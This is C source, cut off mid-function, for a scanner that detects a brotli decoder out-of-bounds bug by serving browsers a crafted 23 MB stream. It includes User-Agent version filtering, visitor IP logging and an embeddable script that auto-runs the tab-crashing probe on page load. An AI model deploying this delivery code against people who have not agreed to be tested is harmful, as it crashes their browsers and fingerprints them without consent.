/*
 * brscan - detector for CVE-2026-111497 (brotli block switch past the ring
 * buffer). A vulnerable decoder answers the stream with 8 391 286 bytes where
 * a patched one stops at 5 098, so the verdict is just the body length.
 *
 * The probe body is identical for everyone: one sealed memfd, sendfile() out of
 * it, no per connection buffers. Waits between the body stages run through a
 * per worker timerfd queue instead of polling.
 *
 *   brscan gen payload.bin
 *   brscan serve [payload.bin|-] [port] [workers]
 *   brscan probe http://host:port/oob?force=1
 *
 * server routes: /oob /report /brscan.js /stats /healthz
 *
 * payload generator derived from MchinaMd57764/CVE-2026-111497-PoC (MIT).
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <brotli/decode.h>
#include <errno.h>
#include <fcntl.h>
#include <ifaddrs.h>
#include <limits.h>
#include <netdb.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <pthread.h>
#include <signal.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/epoll.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/sendfile.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <sys/timerfd.h>
#include <time.h>
#include <unistd.h>

#include "scan.h"

#ifndef MAXCONN
#define MAXCONN          20000
#endif
#define WINDOW           (1024 * 1024)  // per sendfile(); keep it a multiple of the socket buffer
#define TAILSTEP         16
#define HOLDMS           40
#define IDLE_MS          15000
#define KEEPSEEN         (6 * 3600)
#define INBUF_SZ         2048
#define OUTBUF_SZ        2048
#define VULNLEN          8391286
#define VULNTOL          4096
// a patched decoder never gets past 5172 bytes, so anything above that already
// means the switch was accepted; the browser side stops pulling at EARLY
#define EARLY            6000
#define PATCHELEN        5200
// 1.2.0 dies around 5119 bytes, so a crash below this is some other bug
#define CRASH_MIN        5000
#define TAILMS           20
#define ERR_BLOCK_SWITCH (-17)
#define ERR_STALL        (-100)
#define DEFAULT_PAYLOAD_LEN 23068820
#define PROBE_TIMEOUT_MS 30000
#define MAX_OUTPUT       (16u * 1024 * 1024)

enum {
    ST_FREE = 0,
    ST_READING,
    ST_REPLY,
    ST_BODY1,
    ST_HOLD,
    ST_BODY2,
    ST_FINAL_CHUNK
};

struct client {
    int fd;
    int slot;
    int state;
    uint32_t evmask;
    off_t sent;
    size_t left;
    int part;
    int in_hold;
    int tail_wait;
    int close_after;
    int hold_ms;
    int tail_ms;
    int64_t until;
    int64_t last_active;
    struct client *hold_prev;
    struct client *hold_next;
    struct client *free_next;
    char in[INBUF_SZ];
    size_t in_len;
    char out[OUTBUF_SZ];
    size_t out_pos;
    size_t out_len;
    char ip[46];
};

static int payload_fd = -1;
static off_t stage1_len;
static off_t stage2_len;
static off_t payload_len;
static uint8_t stage2_buf[256];

static volatile sig_atomic_t g_stop = 0;
static unsigned long nprobes, nvuln, nother, total_conns;

static __thread int epfd = -1;
static __thread int hold_tfd = -1;
static __thread struct client *free_head;
static __thread int pool_live;
static __thread struct client *active_clients[MAXCONN];
static __thread int nclients;
static __thread struct client *hold_head;
static __thread struct client *hold_tail;

static int tag_listen, tag_timer;

static int trust_proxy;
static const char *bind_addr = "::";
static int default_hold_ms = HOLDMS;
static int default_tail_ms = TAILMS;
static int64_t start_mono;
static int64_t probe_deadline;
static int probe_timeout_ms = PROBE_TIMEOUT_MS;
static int probe_timed_out;

static int64_t nowms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (int64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static int probe_ms_left(void) {
    int64_t left = probe_deadline - nowms();
    if (left <= 0) {
        probe_timed_out = 1;
        return 0;
    }
    return left > INT_MAX ? INT_MAX : (int)left;
}

static void logf_(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof buf, fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    if ((size_t)n >= sizeof buf) n = (int)(sizeof buf - 1);
    ssize_t unused = write(2, buf, (size_t)n);
    (void)unused;
}

static int jsonlog_fd = -1;
static pthread_mutex_t jsonlog_lock = PTHREAD_MUTEX_INITIALIZER;
static const char *variant_name = "leak";

static int64_t epochms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    return (int64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void json_esc(const char *s, char *out, size_t cap) {
    size_t o = 0;
    for (; *s && o + 7 < cap; s++) {
        unsigned char ch = (unsigned char)*s;
        if (ch == '"' || ch == '\\') {
            out[o++] = '\\';
            out[o++] = (char)ch;
        } else if (ch < 0x20) {
            o += (size_t)snprintf(out + o, cap - o, "\\u%04x", ch);
        } else {
            out[o++] = (char)ch;
        }
    }
    out[o] = 0;
}

static void jsonlog(const char *fmt, ...) {
    if (jsonlog_fd < 0) return;
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(buf, sizeof buf, fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    if ((size_t)n >= sizeof buf) n = (int)sizeof buf - 1;
    pthread_mutex_lock(&jsonlog_lock);
    const char *p = buf;
    size_t left = (size_t)n;
    while (left) {
        ssize_t w = write(jsonlog_fd, p, left);
        if (w > 0) { p += w; left -= (size_t)w; continue; }
        if (w < 0 && errno == EINTR) continue;
        break;
    }
    pthread_mutex_unlock(&jsonlog_lock);
}

static uint64_t hashstr(const char *s) {
    uint64_t h = 1469598103934665603ULL;
    for (; *s; s++) {
        h ^= (unsigned char)*s;
        h *= 1099511628211ULL;
    }
    return h;
}

/* ------------------------------- dedupe --------------------------------- */

struct seen {
    uint64_t key;
    int64_t when;
};

static struct seen *seentab;
static size_t seenmask;
static pthread_mutex_t seenlock = PTHREAD_MUTEX_INITIALIZER;

static uint64_t make_seen_key(const char *ip, const char *ua) {
    uint64_t h1 = hashstr(ip);
    uint64_t h2 = hashstr(ua);
    uint64_t k = h1 ^ (h2 * 0x9e3779b97f4a7c15ULL + (h1 << 6) + (h1 >> 2));
    return k ? k : 1;
}

static int seen_check_and_mark(uint64_t key) {
    int64_t now = nowms() / 1000;
    size_t free_idx = (size_t)-1;

    pthread_mutex_lock(&seenlock);
    for (size_t k = 0; k < 16; k++) {
        size_t idx = (key + k) & seenmask;
        struct seen *s = &seentab[idx];

        if (s->key == 0) {
            if (free_idx == (size_t)-1) free_idx = idx;
            break;
        }
        if (s->key == key) {
            if (now - s->when < KEEPSEEN) {
                pthread_mutex_unlock(&seenlock);
                return 1;
            }
            s->when = now;
            pthread_mutex_unlock(&seenlock);
            return 0;
        }
        if (free_idx == (size_t)-1 && (now - s->when) >= KEEPSEEN) {
            free_idx = idx;
        }
    }

    size_t dst = (free_idx != (size_t)-1) ? free_idx : (key & seenmask);
    seentab[dst].key = key;
    seentab[dst].when = now;
    pthread_mutex_unlock(&seenlock);
    return 0;
}

/* ------------------------------- rate limit ------------------------------ */

#define RL_SLOTS 4096

struct rl {
    uint64_t key;
    int64_t start;
    int count;
};

static struct rl rltab[RL_SLOTS];
static pthread_mutex_t rllock = PTHREAD_MUTEX_INITIALIZER;

static int rate_allow(const char *ip, int bucket, int max, int64_t window_ms) {
    // local tests and a local probe should not fight the public limits
    if (!strcmp(ip, "127.0.0.1") || !strcmp(ip, "::1") ||
        !strcmp(ip, "::ffff:127.0.0.1"))
        return 1;

    uint64_t key = hashstr(ip) ^ ((uint64_t)bucket * 0x9e3779b97f4a7c15ULL);
    int64_t now = nowms();
    struct rl *r = &rltab[key & (RL_SLOTS - 1)];

    pthread_mutex_lock(&rllock);
    if (r->key != key || now - r->start >= window_ms) {
        r->key = key;
        r->start = now;
        r->count = 1;
        pthread_mutex_unlock(&rllock);
        return 1;
    }
    int ok = r->count < max;
    if (ok) r->count++;
    pthread_mutex_unlock(&rllock);
    return ok;
}

/* ---------------------- client pool, epoll and hold timer ---------------- */

static int init_worker_pool(void) {
    return 0;
}

// the pool grows in chunks: reserving 20k structs per worker up front costs
// eighty megabytes each, and a scan rarely needs them all
#define POOLCHUNK 128

static struct client *alloc_client(void) {
    if (!free_head) {
        int want = MAXCONN - pool_live;
        if (want <= 0) return NULL;
        if (want > POOLCHUNK) want = POOLCHUNK;

        struct client *chunk = calloc((size_t)want, sizeof *chunk);
        if (!chunk) return NULL;
        pool_live += want;
        for (int i = want - 1; i >= 0; i--) {
            chunk[i].state = ST_FREE;
            chunk[i].free_next = free_head;
            free_head = &chunk[i];
        }
    }
    struct client *c = free_head;
    free_head = c->free_next;
    memset(c, 0, sizeof *c);
    return c;
}

static void free_client(struct client *c) {
    c->state = ST_FREE;
    c->free_next = free_head;
    free_head = c;
}

static void watch(struct client *c, uint32_t events) {
    if (c->evmask == events) return;
    struct epoll_event e = { .events = events, .data.ptr = c };
    if (epoll_ctl(epfd, EPOLL_CTL_MOD, c->fd, &e) == 0)
        c->evmask = events;
}

static void rearm_hold_timer(void) {
    struct itimerspec its = {0};
    if (hold_head) {
        its.it_value.tv_sec  = hold_head->until / 1000;
        its.it_value.tv_nsec = (hold_head->until % 1000) * 1000000L;
    }
    timerfd_settime(hold_tfd, TFD_TIMER_ABSTIME, &its, NULL);
}

static void hold_enqueue(struct client *c, int64_t deadline_ms) {
    c->state = ST_HOLD;
    c->until = deadline_ms;
    c->in_hold = 1;
    c->hold_prev = c->hold_next = NULL;

    // deadlines are not monotonic: a 20 ms tail can queue behind a 40 ms
    // stage pause. keep the list sorted, or the timer fires late.
    struct client *p = hold_tail;
    while (p && p->until > deadline_ms) p = p->hold_prev;

    if (!p) {
        c->hold_next = hold_head;
        if (hold_head) hold_head->hold_prev = c;
        else hold_tail = c;
        hold_head = c;
    } else {
        c->hold_prev = p;
        c->hold_next = p->hold_next;
        if (p->hold_next) p->hold_next->hold_prev = c;
        else hold_tail = c;
        p->hold_next = c;
    }
    rearm_hold_timer();
}

static void hold_unlink(struct client *c) {
    if (!c->in_hold) return;
    int was_head = (hold_head == c);
    if (c->hold_prev) c->hold_prev->hold_next = c->hold_next;
    else hold_head = c->hold_next;
    if (c->hold_next) c->hold_next->hold_prev = c->hold_prev;
    else hold_tail = c->hold_prev;
    c->hold_prev = c->hold_next = NULL;
    c->in_hold = 0;
    if (was_head) rearm_hold_timer();
}

static void drop(struct client *c) {
    if (c->in_hold) hold_unlink(c);
    epoll_ctl(epfd, EPOLL_CTL_DEL, c->fd, NULL);

    int idx = c->slot;
    struct client *last = active_clients[--nclients];
    if (idx < nclients) {
        active_clients[idx] = last;
        last->slot = idx;
    }
    __atomic_fetch_sub(&total_conns, 1, __ATOMIC_RELAXED);
    close(c->fd);
    free_client(c);
}

/* ------------------------------ send machine ----------------------------- */

static void set_cork(int fd, int on) {
    int nodelay = !on;
    if (on) {
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &nodelay, sizeof nodelay);
        setsockopt(fd, IPPROTO_TCP, TCP_CORK, &on, sizeof on);
    } else {
        setsockopt(fd, IPPROTO_TCP, TCP_CORK, &on, sizeof on);
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &nodelay, sizeof nodelay);
    }
}

static int push_out(struct client *c) {
    while (c->out_pos < c->out_len) {
        ssize_t r = send(c->fd, c->out + c->out_pos,
                         c->out_len - c->out_pos, MSG_NOSIGNAL);
        if (r > 0) {
            c->out_pos += (size_t)r;
            c->last_active = nowms();
            continue;
        }
        if (r < 0 && errno == EINTR) continue;
        if (r < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            watch(c, EPOLLOUT);
            return 1;
        }
        return -1;
    }
    c->out_pos = 0;
    c->out_len = 0;
    return 0;
}

static void queue_reply(struct client *c, const char *code, const char *type,
                        const char *body, size_t n, int close_after) {
    int hl = snprintf(c->out, sizeof c->out,
        "HTTP/1.1 %s\r\nContent-Type: %s\r\nContent-Length: %zu\r\n"
        "Cache-Control: no-store\r\nAccess-Control-Allow-Origin: *\r\n"
        "Connection: %s\r\n\r\n",
        code, type, n, close_after ? "close" : "keep-alive");
    if (hl < 0 || (size_t)hl + n > sizeof c->out) {
        drop(c);
        return;
    }
    if (n > 0) memcpy(c->out + hl, body, n);

    c->out_pos = 0;
    c->out_len = (size_t)hl + n;
    c->in_len = 0;
    c->close_after = close_after;
    c->state = ST_REPLY;

    int r = push_out(c);
    if (r < 0) {
        drop(c);
    } else if (r == 0) {
        if (c->close_after) {
            drop(c);
        } else {
            c->state = ST_READING;
            watch(c, EPOLLIN);
        }
    }
}

static void begin_probe(struct client *c) {
    static const char head[] =
        "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Encoding: br\r\n"
        "Transfer-Encoding: chunked\r\nCache-Control: no-store\r\n"
        "Access-Control-Allow-Origin: *\r\nConnection: keep-alive\r\n\r\n";

    set_cork(c->fd, 1);

    memcpy(c->out, head, sizeof head - 1);
    c->out_pos = 0;
    c->out_len = sizeof head - 1;
    c->in_len = 0;
    c->state = ST_BODY1;
    c->sent = 0;
    c->left = 0;
    c->part = 0;
    c->tail_wait = 0;
    __atomic_fetch_add(&nprobes, 1, __ATOMIC_RELAXED);
    watch(c, EPOLLOUT);
}

static int step_body1(struct client *c) {
    for (;;) {
        if (c->out_len > 0) {
            int r = push_out(c);
            if (r != 0) return r;
        }

        if (c->part == 0) {
            off_t rem = stage1_len - c->sent;
            if (rem <= 0) return 0;

            c->left = (size_t)rem < WINDOW ? (size_t)rem : WINDOW;
            int n = snprintf(c->out, sizeof c->out, "%zx\r\n", c->left);
            c->out_pos = 0;
            c->out_len = (size_t)n;
            c->part = 1;
            continue;
        }

        if (c->part == 1) {
            off_t from = c->sent;
            while (c->left > 0) {
                ssize_t r = sendfile(c->fd, payload_fd, &from, c->left);
                if (r > 0) {
                    c->sent = from;
                    c->left -= (size_t)r;
                    c->last_active = nowms();
                    continue;
                }
                if (r == 0) return -1;
                if (errno == EINTR) continue;
                if (errno == EAGAIN || errno == EWOULDBLOCK) {
                    watch(c, EPOLLOUT);
                    return 1;
                }
                return -1;
            }
            c->out[0] = '\r';
            c->out[1] = '\n';
            c->out_pos = 0;
            c->out_len = 2;
            c->part = 2;
            continue;
        }

        if (c->part == 2) {
            c->part = 0;
            if (c->sent >= stage1_len) return 0;
            return 1;
        }
    }
}

static int step_body2(struct client *c) {
    if (c->out_len > 0) {
        int r = push_out(c);
        if (r != 0) return r;
        if (c->sent >= stage2_len) return 0;
    }

    if (c->sent < 0 || c->sent > stage2_len) return -1;
    if (c->sent >= stage2_len) return 0;

    off_t rem = stage2_len - c->sent;
    size_t chunk = (size_t)rem < TAILSTEP ? (size_t)rem : TAILSTEP;

    int hl = snprintf(c->out, sizeof c->out, "%zx\r\n", chunk);
    if (hl < 0 || (size_t)hl + chunk + 2 > sizeof c->out) return -1;

    memcpy(c->out + hl, stage2_buf + c->sent, chunk);
    c->out[hl + chunk]     = '\r';
    c->out[hl + chunk + 1] = '\n';
    c->out_pos = 0;
    c->out_len = (size_t)hl + chunk + 2;
    c->sent += (off_t)chunk;

    int r = push_out(c);
    if (r != 0) return r;
    if (c->sent >= stage2_len) return 0;
    return 1;
}

static void flush_hold_queue(int64_t now) {
    uint64_t exp;
    while (read(hold_tfd, &exp, sizeof exp) > 0) {}

    int changed = 0;
    while (hold_head && hold_head->until <= now) {
        struct client *c = hold_head;
        hold_head = c->hold_next;
        if (hold_head) hold_head->hold_prev = NULL;
        else hold_tail = NULL;
        c->hold_prev = c->hold_next = NULL;
        c->in_hold = 0;

        c->state = ST_BODY2;
        // a stage boundary restarts the tail, a tail pause resumes it
        if (!c->tail_wait) {
            c->sent = 0;
            c->left = 0;
            c->part = 0;
        }
        c->tail_wait = 0;
        c->last_active = now;
        watch(c, EPOLLOUT);
        changed = 1;
    }
    if (changed) rearm_hold_timer();
}

/* -------------------------------- routes --------------------------------- */

static void header_value(const char *req, size_t len, const char *name,
                         char *out, size_t outsz) {
    size_t nl = strlen(name);
    out[0] = '\0';
    for (size_t i = 0; i + nl + 1 < len; i++) {
        if (i > 0 && req[i - 1] != '\n') continue;
        if (strncasecmp(req + i, name, nl) != 0 || req[i + nl] != ':') continue;
        const char *v = req + i + nl + 1;
        const char *end = req + len;
        while (v < end && (*v == ' ' || *v == '\t')) v++;
        size_t j = 0;
        while (v + j < end && v[j] != '\r' && v[j] != '\n' && j + 1 < outsz) {
            unsigned char ch = (unsigned char)v[j];
            out[j] = (ch < 0x20 || ch == 0x7f) ? '?' : (char)ch;
            j++;
        }
        out[j] = '\0';
        return;
    }
}

static void client_addr(struct client *c, const char *req, size_t len) {
    if (!trust_proxy) return;

    char xff[256];
    header_value(req, len, "X-Forwarded-For", xff, sizeof xff);
    if (!xff[0]) header_value(req, len, "CF-Connecting-IP", xff, sizeof xff);

    char *comma = strchr(xff, ',');
    if (comma) *comma = '\0';
    char *p = xff;
    while (*p == ' ' || *p == '\t') p++;
    char *e = p + strlen(p);
    while (e > p && (e[-1] == ' ' || e[-1] == '\t')) *--e = '\0';

    struct in_addr a4;
    struct in6_addr a6;
    if (inet_pton(AF_INET, p, &a4) == 1 || inet_pton(AF_INET6, p, &a6) == 1)
        snprintf(c->ip, sizeof c->ip, "%s", p);
}

static int worth_probing(const char *ua) {
    const char *p = strstr(ua, "OS ");
    int maj = 0, min = 0, pat = 0;
    if (!p || sscanf(p + 3, "%d_%d_%d", &maj, &min, &pat) < 2) return 1;

    // 27.2.1, 26.7.3 and 15.8.3 are the fixed builds. 27.3 beta 1 is still
    // vulnerable, so that branch stays unfiltered until the release ships.
    if (maj == 27) {
        if (min > 3) return 0;
        if (min == 3) return 1;
        if (min == 2) return pat < 1;
        return 1;
    }
    if (maj == 26) {
        if (min > 7) return 0;
        if (min == 7) return pat < 3;
        return 1;
    }
    if (maj == 15) {
        if (min > 8) return 0;
        if (min == 8) return pat < 3;
        return 1;
    }
    return 1;
}

static int query_ms(const char *q, size_t qlen, const char *key, size_t klen,
                    int dflt) {
    const char *p = q ? memmem(q, qlen, key, klen) : NULL;
    if (!p) return dflt;
    p += klen;
    if (p >= q + qlen) return dflt;
    char *end;
    errno = 0;
    long v = strtol(p, &end, 10);
    if (errno || end == p || v < 0 || v > 500) return dflt;
    return (int)v;
}

static void route(struct client *c, const char *req, size_t len) {
    const char *eol = memmem(req, len, "\r\n", 2);
    if (!eol) {
        queue_reply(c, "400 Bad Request", "text/plain", "", 0, 1);
        return;
    }
    size_t line_len = (size_t)(eol - req);
    const char *sp1 = memchr(req, ' ', line_len);
    if (!sp1) {
        queue_reply(c, "400 Bad Request", "text/plain", "", 0, 1);
        return;
    }
    if ((size_t)(sp1 - req) != 3 || memcmp(req, "GET", 3) != 0) {
        queue_reply(c, "405 Method Not Allowed", "text/plain", "", 0, 1);
        return;
    }

    const char *target = sp1 + 1;
    size_t rem = line_len - (size_t)(target - req);
    const char *sp2 = memchr(target, ' ', rem);
    size_t target_len = sp2 ? (size_t)(sp2 - target) : rem;

    const char *qmark = memchr(target, '?', target_len);
    size_t path_len = qmark ? (size_t)(qmark - target) : target_len;
    const char *query = qmark ? qmark + 1 : "";
    size_t query_len = qmark ? (target_len - path_len - 1) : 0;

    char ua[256];
    header_value(req, len, "User-Agent", ua, sizeof ua);
    client_addr(c, req, len);

    if (path_len == 4 && memcmp(target, "/oob", 4) == 0) {
        int force = query_len >= 6 && memmem(query, query_len, "force=", 6) != NULL;
        if (!force) {
            if (!worth_probing(ua)) {
                queue_reply(c, "204 No Content", "text/plain", "", 0, 0);
                logf_("%s UA-SKIP\n", c->ip);
                return;
            }
            if (seen_check_and_mark(make_seen_key(c->ip, ua))) {
                queue_reply(c, "204 No Content", "text/plain", "", 0, 0);
                logf_("%s SEEN\n", c->ip);
                return;
            }
        }
        // 23 MB per hit is cheap for the caller and expensive for us
        if (!rate_allow(c->ip, 0, 30, 60000) ||
            (force && !rate_allow(c->ip, 1, 6, 60000))) {
            queue_reply(c, "429 Too Many Requests", "text/plain", "", 0, 1);
            logf_("%s RATE-LIMIT\n", c->ip);
            return;
        }
        c->hold_ms = query_ms(query, query_len, "hold=", 5, default_hold_ms);
        c->tail_ms = query_ms(query, query_len, "tail=", 5, default_tail_ms);
        logf_("%s PROBE hold=%d tail=%d\n", c->ip, c->hold_ms, c->tail_ms);
        jsonlog("{\"ts\":%lld,\"event\":\"probe\",\"ip\":\"%s\","
                "\"variant\":\"%s\",\"hold\":%d,\"tail\":%d}\n",
                (long long)epochms(), c->ip, variant_name, c->hold_ms, c->tail_ms);
        begin_probe(c);
        return;
    }

    if (path_len == 7 && memcmp(target, "/report", 7) == 0) {
        if (!rate_allow(c->ip, 2, 120, 60000)) {
            queue_reply(c, "429 Too Many Requests", "text/plain", "", 0, 1);
            return;
        }
        const char *p = query_len >= 4 ? memmem(query, query_len, "len=", 4) : NULL;
        long n = p ? strtol(p + 4, NULL, 10) : 0;
        if (n < 0 || n > 100000000) n = 0;
        if (n > PATCHELEN) __atomic_fetch_add(&nvuln, 1, __ATOMIC_RELAXED);
        else __atomic_fetch_add(&nother, 1, __ATOMIC_RELAXED);
        char vb[41];
        size_t vo = 0;
        const char *vp = memmem(query, query_len, "v=", 2);
        if (vp) {
            vp += 2;
            while (vo < sizeof vb - 1 && vp < query + query_len && *vp != '&' &&
                   *vp >= ' ' && *vp <= '~') vb[vo++] = *vp++;
        }
        vb[vo] = 0;
        const char *tp = memmem(query, query_len, "t=", 2);
        long ms = tp ? strtol(tp + 2, NULL, 10) : 0;
        int err = memmem(query, query_len, "err=1", 5) != NULL;
        if (ms < 0 || ms > 100000) ms = 0;
        logf_("%s VERDICT len=%ld ua=\"%.40s\" v=\"%s\" t=%ldms err=%d\n",
              c->ip, n, ua, vb, ms, err);
        char eua[128], ev[128];
        json_esc(ua, eua, sizeof eua);
        json_esc(vb, ev, sizeof ev);
        jsonlog("{\"ts\":%lld,\"event\":\"verdict\",\"ip\":\"%s\","
                "\"variant\":\"%s\",\"len\":%ld,\"ua\":\"%s\",\"q\":\"%s\","
                "\"t\":%ld,\"err\":%d,\"vuln\":%d}\n",
                (long long)epochms(), c->ip, variant_name, n, eua, ev,
                ms, err, n > PATCHELEN ? 1 : 0);
        queue_reply(c, "204 No Content", "text/plain", "", 0, 0);
        return;
    }

    if (path_len == 8 && memcmp(target, "/healthz", 8) == 0) {
        char b[224];
        int n = snprintf(b, sizeof b,
            "{\"ok\":true,\"version\":\"%s\",\"payload\":%lld,"
            "\"probes\":%lu,\"conns\":%lu,\"uptime\":%lld}\n",
            BRSCAN_VERSION, (long long)payload_len,
            __atomic_load_n(&nprobes, __ATOMIC_RELAXED),
            __atomic_load_n(&total_conns, __ATOMIC_RELAXED),
            (long long)((nowms() - start_mono) / 1000));
        if (n < 0) n = 0;
        if ((size_t)n >= sizeof b) n = (int)sizeof b - 1;
        queue_reply(c, "200 OK", "application/json", b, (size_t)n, 0);
        return;
    }

    if (path_len == 6 && memcmp(target, "/stats", 6) == 0) {
        char b[192];
        int n = snprintf(b, sizeof b,
            "{\"probes\":%lu,\"match\":%lu,\"other\":%lu,\"conns\":%lu}\n",
            __atomic_load_n(&nprobes, __ATOMIC_RELAXED),
            __atomic_load_n(&nvuln, __ATOMIC_RELAXED),
            __atomic_load_n(&nother, __ATOMIC_RELAXED),
            __atomic_load_n(&total_conns, __ATOMIC_RELAXED));
        queue_reply(c, "200 OK", "application/json", b, (size_t)n, 0);
        return;
    }

    if (path_len == 10 && memcmp(target, "/brscan.js", 10) == 0) {
        static const char js[] =
            "(function(){\n"
            "  var s = document.currentScript;\n"
            "  var base = s && s.src ? new URL(s.src).origin : location.origin;\n"
            "  function send(q) { fetch(base + '/report?' + q, {cache:'no-store'}).catch(function(){}); }\n"
            "  function run() {\n"
            "    var t0 = Date.now(), total = 0;\n"
            "    var q = location.search ? location.search.slice(1) + '&' : '';\n"
            "    fetch(base + '/oob?' + q + 'force=1', {cache:'no-store'})\n"
            "      .then(function(r) {\n"
            "        var rd = r.body.getReader();\n"
            "        function pump() {\n"
            "          return rd.read().then(function(res) {\n"
            "            if (res.done) return;\n"
            "            total += res.value.byteLength;\n"
            "            if (total > 6000) { rd.cancel(); return; }\n"
            "            return pump();\n"
            "          });\n"
            "        }\n"
            "        return pump();\n"
            "      })\n"
            "      .then(function() { send('len=' + total + '&t=' + (Date.now() - t0) +\n"
            "        '&v=' + encodeURIComponent(location.search.slice(1))); })\n"
            "      .catch(function(e) { send('len=' + total + '&err=1&t=' +\n"
            "        (Date.now() - t0) + '&v=' + encodeURIComponent(location.search.slice(1))); });\n"
            "  }\n"
            "  window.brscan = {run: run};\n"
            "  if (s && s.getAttribute('data-auto') === '1') {\n"
            "    if (document.readyState === 'complete') setTimeout(run, 1500);\n"
            "    else addEventListener('load', function(){ setTimeout(run, 1500); });\n"
            "  }\n"
            "})();\n";
        queue_reply(c, "200 OK", "application/javascript", js, sizeof js - 1, 0);
        return;
    }

    if (path_len == 1 && target[0] == '/') {
        static const char page[] =
            "<!doctype html><meta charset=utf-8>"
            "<meta name=viewport content='width=device-width,initial-scale=1'>"
            "<title>brscan</title>"
            "<pre id=o style='font:13px ui-monospace;white-space:pre-wrap'>brscan</pre>\n"
            "<p style='font:13px system-ui;max-width:40em'>This pulls a 23 MB brotli"
            " stream and can crash a vulnerable browser tab. Run it only on a device"
            " you are allowed to test.</p>\n"
            "<button id=b>Run probe</button>\n"
            "<script>\n"
            "var E = 6000, o = document.getElementById('o'), b = document.getElementById('b');\n"
            "var V = location.search ? location.search.slice(1) : '';\n"
            "var FULL = /(^|&)full=1(&|$)/.test(V);\n"
            "function say(s) { o.textContent += '\\n' + s; }\n"
            "if (V) say('variant ' + V);\n"
            "b.onclick = function() {\n"
            "  b.disabled = true; o.textContent = 'brscan' + (V ? '\\nvariant ' + V : '');\n"
            "  var t0 = Date.now(), total = 0;\n"
            "  fetch('/oob?' + (V ? V + '&' : '') + 'force=1', {cache:'no-store'})\n"
            "    .then(function(r) {\n"
            "      var rd = r.body.getReader();\n"
            "      function pump() {\n"
            "        return rd.read().then(function(res) {\n"
            "          if (res.done) return;\n"
            "          total += res.value.byteLength;\n"
            "          if (total > 12000000) { rd.cancel(); return; }\n"
            "          if (!FULL && total > E) { rd.cancel(); return; }\n"
            "          return pump();\n"
            "        });\n"
            "      }\n"
            "      return pump();\n"
            "    })\n"
            "    .then(function() { done(null); })\n"
            "    .catch(function(e) { done(e); });\n"
            "  function done(err) {\n"
            "    var bad = total > 5200;\n"
            "    var verdict = bad ? 'vulnerable' : total >= 5000 ? 'patched' : 'inconclusive';\n"
            "    say('len=' + total + ' ' + (Date.now() - t0) + 'ms -> ' + verdict);\n"
            "    fetch('/report?len=' + total + (err ? '&err=1' : '') +\n"
            "      '&t=' + (Date.now() - t0) + '&v=' + encodeURIComponent(V),\n"
            "      {cache:'no-store'});\n"
            "    b.disabled = false;\n"
            "  }\n"
            "};\n"
            "</script>\n";
        queue_reply(c, "200 OK", "text/html; charset=utf-8", page, sizeof page - 1, 0);
        return;
    }

    queue_reply(c, "404 Not Found", "text/plain", "brscan\n", 7, 0);
}

/* ------------------------------ worker loop ------------------------------ */

struct worker_arg {
    int port;
    int id;
};

static int listen_socket(int port) {
    char portstr[8];
    snprintf(portstr, sizeof portstr, "%d", port);

    for (int pass = 0; pass < 2; pass++) {
        const char *addr = pass == 0 ? bind_addr : "0.0.0.0";
        if (pass == 1 && strcmp(bind_addr, "::") != 0) break;

        struct addrinfo hints = {
            .ai_family = AF_UNSPEC,
            .ai_socktype = SOCK_STREAM,
            .ai_flags = AI_PASSIVE,
        };
        struct addrinfo *res = NULL;
        int gai = getaddrinfo(addr, portstr, &hints, &res);
        if (gai != 0) continue;

        int ls = -1;
        for (struct addrinfo *ai = res; ai; ai = ai->ai_next) {
            int fd = socket(ai->ai_family,
                            ai->ai_socktype | SOCK_NONBLOCK | SOCK_CLOEXEC,
                            ai->ai_protocol);
            if (fd < 0) continue;

            int one = 1;
            setsockopt(fd, SOL_SOCKET, SO_REUSEPORT, &one, sizeof one);
            setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
            setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof one);
            if (ai->ai_family == AF_INET6) {
                int zero = 0;
                setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof zero);
            }

            if (bind(fd, ai->ai_addr, ai->ai_addrlen) == 0 && listen(fd, 4096) == 0) {
                ls = fd;
                break;
            }
            close(fd);
        }
        freeaddrinfo(res);
        if (ls >= 0) return ls;
    }
    return -1;
}

static void print_endpoints(int port) {
    int wildcard = !strcmp(bind_addr, "::") || !strcmp(bind_addr, "0.0.0.0");
    if (!wildcard) {
        if (strchr(bind_addr, ':'))
            logf_("open http://[%s]:%d/\n", bind_addr, port);
        else
            logf_("open http://%s:%d/\n", bind_addr, port);
        return;
    }

    struct ifaddrs *ifs = NULL;
    if (getifaddrs(&ifs) != 0) {
        logf_("open http://127.0.0.1:%d/\n", port);
        return;
    }

    int shown = 0;
    for (struct ifaddrs *ifa = ifs; ifa; ifa = ifa->ifa_next) {
        if (!ifa->ifa_addr || ifa->ifa_addr->sa_family != AF_INET) continue;
        if (!(ifa->ifa_flags & IFF_UP) || (ifa->ifa_flags & IFF_LOOPBACK)) continue;
        char host[INET_ADDRSTRLEN];
        struct sockaddr_in *sin = (struct sockaddr_in *)ifa->ifa_addr;
        if (!inet_ntop(AF_INET, &sin->sin_addr, host, sizeof host)) continue;
        logf_("open http://%s:%d/ on the device\n", host, port);
        shown++;
    }
    freeifaddrs(ifs);
    if (!shown) logf_("open http://127.0.0.1:%d/\n", port);
}

static void *serve_loop(void *arg) {
    struct worker_arg *wa = arg;
